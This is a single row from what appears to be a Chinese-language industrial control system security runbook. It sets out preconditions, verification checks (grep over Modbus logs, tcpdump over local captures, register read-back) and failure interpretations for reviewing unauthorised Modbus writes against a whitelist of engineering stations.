| 25. 基线收紧 + 异常写入复核（7.3/7.4） | 已知合法写源清单（两台工程站/SCADA）；PROFINET 段隔离策略可下发；工程站已开 4688 + 命令行审计；pcap 至少 7 天滚动、Zeek 原始日志与 pcap 同存 | `grep -Ei 'WRITE' modbus.log` 的源 IP 集合 ⊆ 白名单；`tcpdump -r ot.pcap 'host <写源> and tcp port 502'` 取到原始 PDU 且功能码与 Zeek 记录一致；`read_holding_registers` 回读值与书面原值一致；诊断缓冲区无 STOP/连接资源耗尽事件。四条全过 = 本次写入复核完毕 | 写源不在白名单且回读值已变 = 真异常写入（先写回原值再查人）；回读与原值不一致又无人认领 = 工艺已漂移、基线失效；诊断缓冲区有 STOP 而 Zeek 无对应记录 = 镜像口漏了网段；pcap 已滚掉 = 无法取证；只看 Zeek 不看原始 PDU → 分片/畸形包会被误读功能码 |
